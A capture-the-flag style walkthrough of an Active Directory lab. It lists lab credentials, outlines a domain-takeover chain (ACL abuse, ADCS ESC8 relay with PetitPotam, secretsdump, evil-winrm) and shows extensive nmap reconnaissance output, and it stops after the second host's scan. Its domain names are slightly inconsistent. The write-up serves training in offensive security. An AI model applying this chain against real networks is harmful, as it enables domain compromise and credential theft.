---
title: Dismay Walkthrough
description: "Dismay lab walkthrough: Recycle Bin loot over RDP, a cracked 7z archive, an AD ACL chain (ForcePasswordChange, GenericAll, AddMember), then ADCS ESC8 relay with PetitPotam to dump the domain."
date: 2026-12-21 12:00:00 +0000
categories: [Active Directory, Windows Hacking, ]
tags: [Web Enumeration, Windows, Credential Harvesting, Password Spraying, Lateral Movement]
media_subpath: /assets/img/dismay-walkthrough/
render_with_liquid: false
---

## What are we given with

![What are we given with - Dismay walkthrough, screenshot 1](image.png){: width="459" height="482" }

### Credentials

| Username | xiao.ge          |
| ------------ | -------------- |
| Password | AmBZATVjnH4qo8H4 |

### Scope

| IP          | Domain               |
| ----------- | -------------------- |
| 10.1.243.164 | nexus.sern.local  |
| 10.1.129.178  | DC2.sern.local |
| 10.1.169.157 | DC01.sern.local      |

## Machine Specific Summary

* [ ] Nmap the three hosts: `Nexus` (workstation), `DC2` and `DC1`.
* [ ] Enumeration
    * [ ] `Nexus`: HTTP, SMB and RDP with the given credentials (`xiao.ge`).
* [ ] Initial Access
    * [ ] RDP to `Nexus` as `xiao.ge`.
        * [ ] Restored the files in the Recycle Bin: user names, a user and password, and a password-protected 7z file.
        * [ ] Copied the files to the `WsusContent` share and downloaded them with `smbclient`.
    * [ ] Password spraying with the found credentials didn't work.
    * [ ] Cracked the 7z file (`7z2john`) with a password found earlier: credentials for `guy.rookie` and `svc_scanner`, valid on DC1 and DC2.
* [ ] Privilege Escalation
    * [ ] Bloodhound: `Guy.Rookie` has `ForcePasswordChange` over `Jena.Yamazaki`, so reset that account's password.
    * [ ] `Jena.Yamazaki` has `GenericAll` over `Mike.Silver`: targeted Kerberoasting failed, a password change worked.
    * [ ] `Mike.Silver` has `AddMember` over `Shares_operators`, so added `mike.silver` to the group.
    * [ ] ADCS ESC8: `certipy-ad find`, then `ntlmrelayx` to the certificate web enrollment and PetitPotam against DC1 gave `DC1$` credentials.
    * [ ] `impacket-secretsdump` as `DC1$` dumped the Administrator hash, then `evil-winrm` as Administrator.

---

## Pre-Requisites before Starting the Hack

### Prepare Hosts File

```
for i in 10.1.243.164 10.1.129.178 10.1.169.157; do nxc smb $i --generate-hosts-file hosts.txt; done;
cat host.txt
```

![Prepare Hosts File - Dismay walkthrough, screenshot 2](image-1.png){: width="947" height="314" }

![Prepare Hosts File - Dismay walkthrough, screenshot 3](image-2.png){: width="920" height="401" }

### List all users

For this the credentials should work. But we failed

![List all users - Dismay walkthrough, screenshot 4](image-3.png){: width="948" height="281" }

---

# Starting of Walkthrough
## Enumeration
---
We will start by initiating Nmap scan on the connected network - this confirms there is no Pivoting in this machine scenario.
### 10.1.243.164 Nmap scan. (Workstation)

```
# Nmap 7.99 scan initiated Mon Dec 21 13:37:48 2026 as: /usr/lib/nmap/nmap -vvv -p 80,135,139,445,3389,5985,8530,8531,49667,49668 -sV -v -A -Pn -oN nmap.txt 10.1.243.164
Nmap scan report for 10.1.243.164
Host is up, received user-set (0.20s latency).
Scanned at 2026-12-21 13:37:49 UTC for 109s

PORT      STATE SERVICE       REASON          VERSION
80/tcp    open  http          syn-ack ttl 126 Microsoft IIS httpd 10.0
|_http-title: IIS Windows Server
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds? syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
| ssl-cert: Subject: commonName=EC2AMAZ-GQCP864
| Issuer: commonName=EC2AMAZ-GQCP864
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-20T13:17:41
| Not valid after:  2027-06-21T13:17:41
| MD5:     cf3e 9585 5371 3a04 f821 08a7 a749 8003
| SHA-1:   d06f 19c6 24e1 87eb 57f8 aae2 222c 47d2 56ae eb94
| SHA-256: 3683 5ae0 a65c 44ed 9669 e7f3 62da e016 7d4b bc66 faff f4f0 7131 2112 0cc4 6412
| -----BEGIN CERTIFICATE-----
| MIIC4jCCAcqgAwIBAgIQe1m9yU7GPKNMgAV+tE/5TjANBgkqhkiG9w0BAQsFADAa
| MRgwFgYDVQQDEw9FQzJBTUFaLUdRQ1A4NjQwHhcNMjYxMjIwMTMxNzQxWhcNMjcw
| NjIxMTMxNzQxWjAaMRgwFgYDVQQDEw9FQzJBTUFaLUdRQ1A4NjQwggEiMA0GCSqG
| SIb3DQEBAQUAA4IBDwAwggEKAoIBAQDPEdPsKfTmxmULLIlH3n0VfwgMfc5t5cmZ
| 80onQkNdf46aqyCK3InWL9Btf0Mh+pFGSjLfRGG5ioQiJKIoz3w0uqAjILCwFkQH
| KJ7wYlay8RQXcToF/eFN/Asy2YPTsOiCVmk43+kZno2Z7uzr4IfdCGgzRXS+bP/G
| PdMFhtyNcd+o1SoDHvlmn4I4FGliAmjrqUNPm8i1k0VUKGPCc1169H+Qdu+yDmOf
| mNUldf9u1t3T9oyiYUI9xr7c+dMW37RlZWGqif/gR245geC5+7NGeGMLArQQc4r+
| I1kofXRZEdTAyR+9z9wq3sFbdLmTcqlB3R+arvu3F58Qba8gBRn1AgMBAAGjJDAi
| MBMGA1UdJQQMMAoGCCsGAQUFBwMBMAsGA1UdDwQEAwIEMDANBgkqhkiG9w0BAQsF
| AAOCAQEAKctYCbQU/VtNea2ypOue0v+9vXkit/nhu60BlwVobC38GvVOy4B1NDS+
| XkP+HetLoS4hoJhqeK3N4Od0MBMOtEBDsorOagAjJFv4mQeTuEPBPXdV0sZ08CWF
| HmCHmDikf9jV5X7g8liS6GGsmNu32fAFBKC6h1IXEmF+8zIImXXPFnJrXSkov7ck
| Co2lWeIsMRUPaRgc/JStd6dRgtoDgqjA858AMBDHXrcC5YT36j6d9YbbaM/iFh0p
| qzlIDxIlJaPEvOOytA97vJo5k4efDqD7O8F7/s12wYnya5YY2UP9kcj2y1oZghYq
| 2bilYFtHC9E7WnL1qBxHURacuhhSOw==
|_-----END CERTIFICATE-----
|_ssl-date: 2026-12-21T13:39:37+00:00; 0s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: EC2AMAZ-GQCP864
|   NetBIOS_Domain_Name: EC2AMAZ-GQCP864
|   NetBIOS_Computer_Name: EC2AMAZ-GQCP864
|   DNS_Domain_Name: EC2AMAZ-GQCP864
|   DNS_Computer_Name: EC2AMAZ-GQCP864
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-21T13:38:58+00:00
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
8530/tcp  open  http          syn-ack ttl 126 Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
|_http-title: Site doesn't have a title.
8531/tcp  open  unknown       syn-ack ttl 126
49667/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49668/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
TCP/IP fingerprint:
SCAN(V=7.99%E=4%D=12/21%OT=80%CT=%CU=%PV=Y%DS=3%DC=T%G=N%TM=6B292C1A%P=x86_64-pc-linux-gnu)
SEQ(SP=100%GCD=1%ISR=10C%TI=I%TS=A)
SEQ(SP=105%GCD=1%ISR=10A%TI=I%TS=A)
OPS(O1=M510NW8ST11%O2=M510NW8ST11%O3=M510NW8NNT11%O4=M510NW8ST11%O5=M510NW8ST11%O6=M510ST11)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FFDC)
ECN(R=Y%DF=Y%TG=80%W=FFFF%O=M510NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=N)

Uptime guess: 0.015 days (since Mon Dec 21 13:17:34 2026)
Network Distance: 3 hops
TCP Sequence Prediction: Difficulty=256 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 0s, deviation: 0s, median: 0s
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 59837/tcp): CLEAN (Timeout)
|   Check 2 (port 58332/tcp): CLEAN (Timeout)
|   Check 3 (port 48910/udp): CLEAN (Timeout)
|   Check 4 (port 30498/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb2-time: 
|   date: 2026-12-21T13:39:00
|_  start_date: N/A

TRACEROUTE (using port 135/tcp)
HOP RTT       ADDRESS
1   206.70 ms 10.200.0.1
2   ...
3   208.58 ms 10.1.243.164

Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Mon Dec 21 13:39:38 2026 -- 1 IP address (1 host up) scanned in 109.81 seconds
```

### 10.1.129.178 Nmap scan. (DC2)

```
# Nmap 7.99 scan initiated Mon Dec 21 13:39:13 2026 as: /usr/lib/nmap/nmap -vvv -p 53,80,88,135,139,389,443,445,464,593,636,3268,3269,3389,5985,9389,49664,49669,49675,49676,49688,51056,53850,60908 -sV -v -A -Pn -oN nmap.txt 10.1.129.178
Nmap scan report for 10.1.129.178
Host is up, received user-set (0.19s latency).
Scanned at 2026-12-21 13:39:14 UTC for 122s

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
80/tcp    open  http          syn-ack ttl 126 Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-21 13:39:21Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: dismay.hsm, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC2.dismay.hsm
| Issuer: commonName=dismay-DC2-CA/domainComponent=dismay
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-21T13:09:20
| Not valid after:  2027-12-21T13:09:20
| MD5:     96db 6f96 9e51 584d a4b3 58ce 13b6 fef6
| SHA-1:   bc56 ff41 f182 af8c a0c6 b05d c2a8 ff12 f7bf 6954
| SHA-256: b3d3 4154 537c f463 c2e2 cf8b bf0c 3ac6 c494 75c9 ebe9 ebf1 2a8c 5493 cbfd 21cc
| -----BEGIN CERTIFICATE-----
| MIIFuzCCBKOgAwIBAgITMgAAAAttcIIjxJvQhwAAAAAACzANBgkqhkiG9w0BAQsF
| ADBFMRMwEQYKCZImiZPyLGQBGRYDaHNtMRYwFAYKCZImiZPyLGQBGRYGZGlzbWF5
| MRYwFAYDVQQDEw1kaXNtYXktREMyLUNBMB4XDTI2MTIyMTEzMDkyMFoXDTI3MTIy
| MTEzMDkyMFowADCCASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBAOnvg8oJ
| fSnHBNqVmCRdu1J1xpKIoW/ATOJf6WqAKnuNwS39+KQ7MqxN87j2HFcvWfY/cCFM
| gu72COxuqCLiA3Tjfh+nn2SdAyR/MHhNingbn49olqnQJJ1A6FA9zDWWFRpESQRF
| w4YsggzIKyfdSMujamyg0/1wQtFl3J3BdoXYY+mE/1m/wnqR7NU6/HoNsonn/1+A
| 17fXhtkMqgxTBOu4/jNUbP9Y+FUZrdSWbRf6PEKDe8rSNVFAD7hYNtsH8d+5DWGF
| LwFut4/zZJpBLzHs+Dyp/m3pABXeYRzO4g55u4hiIrYSwQWn29PkheAvFluFrVLB
| Q2kIBh0QSBPXgQUCAwEAAaOCAucwggLjMDYGCSsGAQQBgjcVBwQpMCcGHysGAQQB
| gjcVCIaL0m2Ci5EUh92XI52yC6bSAYFiARwCAW4CAQAwKQYDVR0lBCIwIAYIKwYB
| BQUHAwIGCCsGAQUFBwMBBgorBgEEAYI3FAICMA4GA1UdDwEB/wQEAwIFoDA1Bgkr
| BgEEAYI3FQoEKDAmMAoGCCsGAQUFBwMCMAoGCCsGAQUFBwMBMAwGCisGAQQBgjcU
| AgIwHQYDVR0OBBYEFDO3zxxfy37j06cjQCUcuLcxVN6cMB8GA1UdIwQYMBaAFHI7
| Ij9AJZCE3+8DLQ5ONXqWHXZpMIHGBgNVHR8Egb4wgbswgbiggbWggbKGga9sZGFw
| Oi8vL0NOPWRpc21heS1EQzItQ0EsQ049REMyLENOPUNEUCxDTj1QdWJsaWMlMjBL
| ZXklMjBTZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPWRp
| c21heSxEQz1oc20/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVj
| dENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIG+BggrBgEFBQcBAQSBsTCBrjCB
| qwYIKwYBBQUHMAKGgZ5sZGFwOi8vL0NOPWRpc21heS1EQzItQ0EsQ049QUlBLENO
| PVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3Vy
| YXRpb24sREM9ZGlzbWF5LERDPWhzbT9jQUNlcnRpZmljYXRlP2Jhc2U/b2JqZWN0
| Q2xhc3M9Y2VydGlmaWNhdGlvbkF1dGhvcml0eTAcBgNVHREBAf8EEjAQgg5EQzIu
| ZGlzbWF5LmhzbTBPBgkrBgEEAYI3GQIEQjBAoD4GCisGAQQBgjcZAgGgMAQuUy0x
| LTUtMjEtMTM1OTUwMTk2Mi00MDY0NjM0ODQxLTM1NTg1NTk3MzEtMTExNDANBgkq
| hkiG9w0BAQsFAAOCAQEAGHjYI6k0SfSU8YPVJCoDWkeky0Tr1/p/QF1d0ObG1Pcq
| /H362vkhKAazvVz/tww0D7+Mp9VHvTbtl7hd/SHoLmlaaVoDXt7SFZmg75W/jRyW
| Akv5OlRKkj9YMkopDuq1d9Li5eVGHfM18sJ1g/P/1A9iqss6V3Q9MPCldy1vleFv
| QWTIyllr9PotgVTEsPY9iT58kHo+IuhWbKOwySN7SBrZV9vdtXIEb8jeP041od/z
| mcQEmCOCTlGrSWoMj0lfgZb2UySCgccG9Rxoam60z78EiFyZqqvxha0hHpXHXknc
| utjs2e+fnovfG6JcYrdu7glwfsKL9CrAIqRYkqNfdA==
|_-----END CERTIFICATE-----
443/tcp   open  https?        syn-ack ttl 126
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: dismay.hsm, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC2.dismay.hsm
| Issuer: commonName=dismay-DC2-CA/domainComponent=dismay
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-21T13:09:20
| Not valid after:  2027-12-21T13:09:20
| MD5:     96db 6f96 9e51 584d a4b3 58ce 13b6 fef6
| SHA-1:   bc56 ff41 f182 af8c a0c6 b05d c2a8 ff12 f7bf 6954
| SHA-256: b3d3 4154 537c f463 c2e2 cf8b bf0c 3ac6 c494 75c9 ebe9 ebf1 2a8c 5493 cbfd 21cc
| -----BEGIN CERTIFICATE-----
| MIIFuzCCBKOgAwIBAgITMgAAAAttcIIjxJvQhwAAAAAACzANBgkqhkiG9w0BAQsF
| ADBFMRMwEQYKCZImiZPyLGQBGRYDaHNtMRYwFAYKCZImiZPyLGQBGRYGZGlzbWF5
| MRYwFAYDVQQDEw1kaXNtYXktREMyLUNBMB4XDTI2MTIyMTEzMDkyMFoXDTI3MTIy
| MTEzMDkyMFowADCCASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBAOnvg8oJ
| fSnHBNqVmCRdu1J1xpKIoW/ATOJf6WqAKnuNwS39+KQ7MqxN87j2HFcvWfY/cCFM
| gu72COxuqCLiA3Tjfh+nn2SdAyR/MHhNingbn49olqnQJJ1A6FA9zDWWFRpESQRF
| w4YsggzIKyfdSMujamyg0/1wQtFl3J3BdoXYY+mE/1m/wnqR7NU6/HoNsonn/1+A
| 17fXhtkMqgxTBOu4/jNUbP9Y+FUZrdSWbRf6PEKDe8rSNVFAD7hYNtsH8d+5DWGF
| LwFut4/zZJpBLzHs+Dyp/m3pABXeYRzO4g55u4hiIrYSwQWn29PkheAvFluFrVLB
| Q2kIBh0QSBPXgQUCAwEAAaOCAucwggLjMDYGCSsGAQQBgjcVBwQpMCcGHysGAQQB
| gjcVCIaL0m2Ci5EUh92XI52yC6bSAYFiARwCAW4CAQAwKQYDVR0lBCIwIAYIKwYB
| BQUHAwIGCCsGAQUFBwMBBgorBgEEAYI3FAICMA4GA1UdDwEB/wQEAwIFoDA1Bgkr
| BgEEAYI3FQoEKDAmMAoGCCsGAQUFBwMCMAoGCCsGAQUFBwMBMAwGCisGAQQBgjcU
| AgIwHQYDVR0OBBYEFDO3zxxfy37j06cjQCUcuLcxVN6cMB8GA1UdIwQYMBaAFHI7
| Ij9AJZCE3+8DLQ5ONXqWHXZpMIHGBgNVHR8Egb4wgbswgbiggbWggbKGga9sZGFw
| Oi8vL0NOPWRpc21heS1EQzItQ0EsQ049REMyLENOPUNEUCxDTj1QdWJsaWMlMjBL
| ZXklMjBTZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPWRp
| c21heSxEQz1oc20/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVj
| dENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIG+BggrBgEFBQcBAQSBsTCBrjCB
| qwYIKwYBBQUHMAKGgZ5sZGFwOi8vL0NOPWRpc21heS1EQzItQ0EsQ049QUlBLENO
| PVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3Vy
| YXRpb24sREM9ZGlzbWF5LERDPWhzbT9jQUNlcnRpZmljYXRlP2Jhc2U/b2JqZWN0
| Q2xhc3M9Y2VydGlmaWNhdGlvbkF1dGhvcml0eTAcBgNVHREBAf8EEjAQgg5EQzIu
| ZGlzbWF5LmhzbTBPBgkrBgEEAYI3GQIEQjBAoD4GCisGAQQBgjcZAgGgMAQuUy0x
| LTUtMjEtMTM1OTUwMTk2Mi00MDY0NjM0ODQxLTM1NTg1NTk3MzEtMTExNDANBgkq
| hkiG9w0BAQsFAAOCAQEAGHjYI6k0SfSU8YPVJCoDWkeky0Tr1/p/QF1d0ObG1Pcq
| /H362vkhKAazvVz/tww0D7+Mp9VHvTbtl7hd/SHoLmlaaVoDXt7SFZmg75W/jRyW
| Akv5OlRKkj9YMkopDuq1d9Li5eVGHfM18sJ1g/P/1A9iqss6V3Q9MPCldy1vleFv
| QWTIyllr9PotgVTEsPY9iT58kHo+IuhWbKOwySN7SBrZV9vdtXIEb8jeP041od/z
| mcQEmCOCTlGrSWoMj0lfgZb2UySCgccG9Rxoam60z78EiFyZqqvxha0hHpXHXknc
| utjs2e+fnovfG6JcYrdu7glwfsKL9CrAIqRYkqNfdA==
|_-----END CERTIFICATE-----
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: dismay.hsm, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC2.dismay.hsm
| Issuer: commonName=dismay-DC2-CA/domainComponent=dismay
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-21T13:09:20
| Not valid after:  2027-12-21T13:09:20
| MD5:     96db 6f96 9e51 584d a4b3 58ce 13b6 fef6
| SHA-1:   bc56 ff41 f182 af8c a0c6 b05d c2a8 ff12 f7bf 6954
| SHA-256: b3d3 4154 537c f463 c2e2 cf8b bf0c 3ac6 c494 75c9 ebe9 ebf1 2a8c 5493 cbfd 21cc
| -----BEGIN CERTIFICATE-----
| MIIFuzCCBKOgAwIBAgITMgAAAAttcIIjxJvQhwAAAAAACzANBgkqhkiG9w0BAQsF
| ADBFMRMwEQYKCZImiZPyLGQBGRYDaHNtMRYwFAYKCZImiZPyLGQBGRYGZGlzbWF5
| MRYwFAYDVQQDEw1kaXNtYXktREMyLUNBMB4XDTI2MTIyMTEzMDkyMFoXDTI3MTIy
| MTEzMDkyMFowADCCASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBAOnvg8oJ
| fSnHBNqVmCRdu1J1xpKIoW/ATOJf6WqAKnuNwS39+KQ7MqxN87j2HFcvWfY/cCFM
| gu72COxuqCLiA3Tjfh+nn2SdAyR/MHhNingbn49olqnQJJ1A6FA9zDWWFRpESQRF
| w4YsggzIKyfdSMujamyg0/1wQtFl3J3BdoXYY+mE/1m/wnqR7NU6/HoNsonn/1+A
| 17fXhtkMqgxTBOu4/jNUbP9Y+FUZrdSWbRf6PEKDe8rSNVFAD7hYNtsH8d+5DWGF
| LwFut4/zZJpBLzHs+Dyp/m3pABXeYRzO4g55u4hiIrYSwQWn29PkheAvFluFrVLB
| Q2kIBh0QSBPXgQUCAwEAAaOCAucwggLjMDYGCSsGAQQBgjcVBwQpMCcGHysGAQQB
| gjcVCIaL0m2Ci5EUh92XI52yC6bSAYFiARwCAW4CAQAwKQYDVR0lBCIwIAYIKwYB
| BQUHAwIGCCsGAQUFBwMBBgorBgEEAYI3FAICMA4GA1UdDwEB/wQEAwIFoDA1Bgkr
| BgEEAYI3FQoEKDAmMAoGCCsGAQUFBwMCMAoGCCsGAQUFBwMBMAwGCisGAQQBgjcU
| AgIwHQYDVR0OBBYEFDO3zxxfy37j06cjQCUcuLcxVN6cMB8GA1UdIwQYMBaAFHI7
| Ij9AJZCE3+8DLQ5ONXqWHXZpMIHGBgNVHR8Egb4wgbswgbiggbWggbKGga9sZGFw
| Oi8vL0NOPWRpc21heS1EQzItQ0EsQ049REMyLENOPUNEUCxDTj1QdWJsaWMlMjBL
| ZXklMjBTZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPWRp
| c21heSxEQz1oc20/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVj
| dENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIG+BggrBgEFBQcBAQSBsTCBrjCB
| qwYIKwYBBQUHMAKGgZ5sZGFwOi8vL0NOPWRpc21heS1EQzItQ0EsQ049QUlBLENO
| PVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3Vy
| YXRpb24sREM9ZGlzbWF5LERDPWhzbT9jQUNlcnRpZmljYXRlP2Jhc2U/b2JqZWN0
| Q2xhc3M9Y2VydGlmaWNhdGlvbkF1dGhvcml0eTAcBgNVHREBAf8EEjAQgg5EQzIu
| ZGlzbWF5LmhzbTBPBgkrBgEEAYI3GQIEQjBAoD4GCisGAQQBgjcZAgGgMAQuUy0x
| LTUtMjEtMTM1OTUwMTk2Mi00MDY0NjM0ODQxLTM1NTg1NTk3MzEtMTExNDANBgkq
| hkiG9w0BAQsFAAOCAQEAGHjYI6k0SfSU8YPVJCoDWkeky0Tr1/p/QF1d0ObG1Pcq
| /H362vkhKAazvVz/tww0D7+Mp9VHvTbtl7hd/SHoLmlaaVoDXt7SFZmg75W/jRyW
| Akv5OlRKkj9YMkopDuq1d9Li5eVGHfM18sJ1g/P/1A9iqss6V3Q9MPCldy1vleFv
| QWTIyllr9PotgVTEsPY9iT58kHo+IuhWbKOwySN7SBrZV9vdtXIEb8jeP041od/z
| mcQEmCOCTlGrSWoMj0lfgZb2UySCgccG9Rxoam60z78EiFyZqqvxha0hHpXHXknc
| utjs2e+fnovfG6JcYrdu7glwfsKL9CrAIqRYkqNfdA==
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
3269/tcp  open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: dismay.hsm, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC2.dismay.hsm
| Issuer: commonName=dismay-DC2-CA/domainComponent=dismay
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-21T13:09:20
| Not valid after:  2027-12-21T13:09:20
| MD5:     96db 6f96 9e51 584d a4b3 58ce 13b6 fef6
| SHA-1:   bc56 ff41 f182 af8c a0c6 b05d c2a8 ff12 f7bf 6954
| SHA-256: b3d3 4154 537c f463 c2e2 cf8b bf0c 3ac6 c494 75c9 ebe9 ebf1 2a8c 5493 cbfd 21cc
| -----BEGIN CERTIFICATE-----
| MIIFuzCCBKOgAwIBAgITMgAAAAttcIIjxJvQhwAAAAAACzANBgkqhkiG9w0BAQsF
| ADBFMRMwEQYKCZImiZPyLGQBGRYDaHNtMRYwFAYKCZImiZPyLGQBGRYGZGlzbWF5
| MRYwFAYDVQQDEw1kaXNtYXktREMyLUNBMB4XDTI2MTIyMTEzMDkyMFoXDTI3MTIy
| MTEzMDkyMFowADCCASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBAOnvg8oJ
| fSnHBNqVmCRdu1J1xpKIoW/ATOJf6WqAKnuNwS39+KQ7MqxN87j2HFcvWfY/cCFM
| gu72COxuqCLiA3Tjfh+nn2SdAyR/MHhNingbn49olqnQJJ1A6FA9zDWWFRpESQRF
| w4YsggzIKyfdSMujamyg0/1wQtFl3J3BdoXYY+mE/1m/wnqR7NU6/HoNsonn/1+A
| 17fXhtkMqgxTBOu4/jNUbP9Y+FUZrdSWbRf6PEKDe8rSNVFAD7hYNtsH8d+5DWGF
| LwFut4/zZJpBLzHs+Dyp/m3pABXeYRzO4g55u4hiIrYSwQWn29PkheAvFluFrVLB
| Q2kIBh0QSBPXgQUCAwEAAaOCAucwggLjMDYGCSsGAQQBgjcVBwQpMCcGHysGAQQB
| gjcVCIaL0m2Ci5EUh92XI52yC6bSAYFiARwCAW4CAQAwKQYDVR0lBCIwIAYIKwYB
| BQUHAwIGCCsGAQUFBwMBBgorBgEEAYI3FAICMA4GA1UdDwEB/wQEAwIFoDA1Bgkr
| BgEEAYI3FQoEKDAmMAoGCCsGAQUFBwMCMAoGCCsGAQUFBwMBMAwGCisGAQQBgjcU
| AgIwHQYDVR0OBBYEFDO3zxxfy37j06cjQCUcuLcxVN6cMB8GA1UdIwQYMBaAFHI7
| Ij9AJZCE3+8DLQ5ONXqWHXZpMIHGBgNVHR8Egb4wgbswgbiggbWggbKGga9sZGFw
| Oi8vL0NOPWRpc21heS1EQzItQ0EsQ049REMyLENOPUNEUCxDTj1QdWJsaWMlMjBL
| ZXklMjBTZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPWRp
| c21heSxEQz1oc20/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVj
| dENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIG+BggrBgEFBQcBAQSBsTCBrjCB
| qwYIKwYBBQUHMAKGgZ5sZGFwOi8vL0NOPWRpc21heS1EQzItQ0EsQ049QUlBLENO
| PVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3Vy
| YXRpb24sREM9ZGlzbWF5LERDPWhzbT9jQUNlcnRpZmljYXRlP2Jhc2U/b2JqZWN0
| Q2xhc3M9Y2VydGlmaWNhdGlvbkF1dGhvcml0eTAcBgNVHREBAf8EEjAQgg5EQzIu
| ZGlzbWF5LmhzbTBPBgkrBgEEAYI3GQIEQjBAoD4GCisGAQQBgjcZAgGgMAQuUy0x
| LTUtMjEtMTM1OTUwMTk2Mi00MDY0NjM0ODQxLTM1NTg1NTk3MzEtMTExNDANBgkq
| hkiG9w0BAQsFAAOCAQEAGHjYI6k0SfSU8YPVJCoDWkeky0Tr1/p/QF1d0ObG1Pcq
| /H362vkhKAazvVz/tww0D7+Mp9VHvTbtl7hd/SHoLmlaaVoDXt7SFZmg75W/jRyW
| Akv5OlRKkj9YMkopDuq1d9Li5eVGHfM18sJ1g/P/1A9iqss6V3Q9MPCldy1vleFv
| QWTIyllr9PotgVTEsPY9iT58kHo+IuhWbKOwySN7SBrZV9vdtXIEb8jeP041od/z
| mcQEmCOCTlGrSWoMj0lfgZb2UySCgccG9Rxoam60z78EiFyZqqvxha0hHpXHXknc
| utjs2e+fnovfG6JcYrdu7glwfsKL9CrAIqRYkqNfdA==
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
